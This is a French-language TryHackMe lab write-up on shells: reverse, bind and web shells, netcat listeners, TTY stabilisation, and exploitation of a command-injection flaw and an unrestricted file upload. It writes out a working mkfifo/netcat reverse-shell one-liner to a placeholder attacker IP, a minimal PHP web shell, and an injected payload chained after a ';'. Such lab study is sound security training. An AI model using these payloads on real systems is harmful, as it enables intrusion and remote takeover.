### Writeup TryHackMe : Shells Overview
-   **Parcours :** Cyber Security 101
-   **Module :** Exploitation Basics
-   **Date :** 29/11/2026
-   **Niveau :** Débutant

---

#### Objectifs de la Room
Comprendre les mécanismes fondamentaux de prise de contrôle à distance d'un système compromis via différents types de shells (Reverse Shell, Bind Shell, Web Shell), maîtriser les outils d'écoute et de stabilisation associés, et mettre en pratique ces notions sur deux vulnérabilités applicatives concrètes : une injection de commandes (`Command Injection`) et un téléversement de fichier non restreint (`Unrestricted File Upload`).

#### Notions clés
##### 1. Typologie des Shells
-   **Reverse Shell (Shell inversé) :** la machine cible initialise la connexion réseau vers le port en écoute sur la machine de l'attaquant (`Listener`). Permet de contourner les pare-feux filtrant les connexions entrantes sur le serveur cible.
-   **Bind Shell (Shell de liaison) :** la machine cible ouvre un port local en écoute auquel l'attaquant se connecte directement. Utilisé lorsque les connexions sortantes de la cible sont bloquées mais que les ports entrants restent accessibles.
-   **Web Shell :** script malveillant (PHP, ASP, JSP, CGI) déposé sur un serveur web compromis, exécutant des commandes système via des requêtes HTTP/HTTPS (ex. paramètre GET `?cmd=`). Fonctionne de manière *stateless* (sans état) : chaque requête repart du répertoire d'hébergement du script.

##### 2. Écouteurs (Listeners), Stabilisation et Payloads
-   **Outils d'écoute courants :**
  -   `nc -lvnp <PORT>` : utilitaire Netcat standard (`-l` écoute, `-v` verbeux, `-n` sans résolution DNS, `-p` port local).
  -   `rlwrap nc -lvnp <PORT>` : encapsule Netcat pour restaurer l'historique des commandes et les flèches directionnelles.
  -   `ncat` / `socat` : alternatives avancées supportant le chiffrement SSL/TLS et des sessions pleinement interactives.
-   **Stabilisation d'un shell Linux (TTY) :**
  -   Génération d'un pseudo-terminal : `python3 -c 'import pty; pty.spawn("/bin/bash")'`
  -   Définition de la variable d'environnement : `export TERM=xterm`
  -   Passage en mode brut local : `Ctrl + Z` puis `stty raw -echo; fg`
-   **Payloads classiques :**
  -   **Reverse Shell via tube nommé (Netcat / `mkfifo`) :**
      `rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | sh -i 2>&1 | nc <IP_ATTAQUANT> <PORT> >/tmp/f`
  -   **Web Shell PHP minimaliste :**
      `<?php if(isset($_GET["cmd"])){ system($_GET["cmd"]); } ?>`

##### 3. Exploitation pratique (Tâche 8)
-   **Vecteur 1 — Command Injection vers Reverse Shell (`Port 8081`) :**
  -   **Reconnaissance :** l'application *Hash The File* exécute `/usr/bin/sha256sum <input>` sans filtrer les séparateurs de commandes.
  -   **Exploitation :** ouverture d'un listener (`nc -lvnp 4444`) sur l'AttackBox, puis injection du payload via le séparateur `;` (`hello.txt; rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | sh -i 2>&1 | nc <IP_ATTAQUANT> 4444 >/tmp/f`).
  -   **Post-exploitation :** réception du shell distant, navigation jusqu'à la racine (`cd /`) et lecture du premier flag (`cat /<flag_1>`).
-   **Vecteur 2 — Unrestricted File Upload vers Web Shell (`Port 8082`) :**
  -   **Reconnaissance :** le formulaire de dépôt de CV (*Data Scientist Position*) accepte n'importe quel type de fichier sans validation d'extension ni de type MIME.
  -   **Exploitation :** création et téléversement du fichier `shell.php`, puis exécution de commandes système via son URL publique (`/uploads/shell.php?cmd=whoami` $\rightarrow$ `www-data`).
  -   **Post-exploitation :** utilisation de chemins absolus encodés en URL (`?cmd=ls%20/` puis `?cmd=cat%20/<flag_2>`) pour contourner l'aspect *stateless* du Web Shell et lire le second flag à la racine.
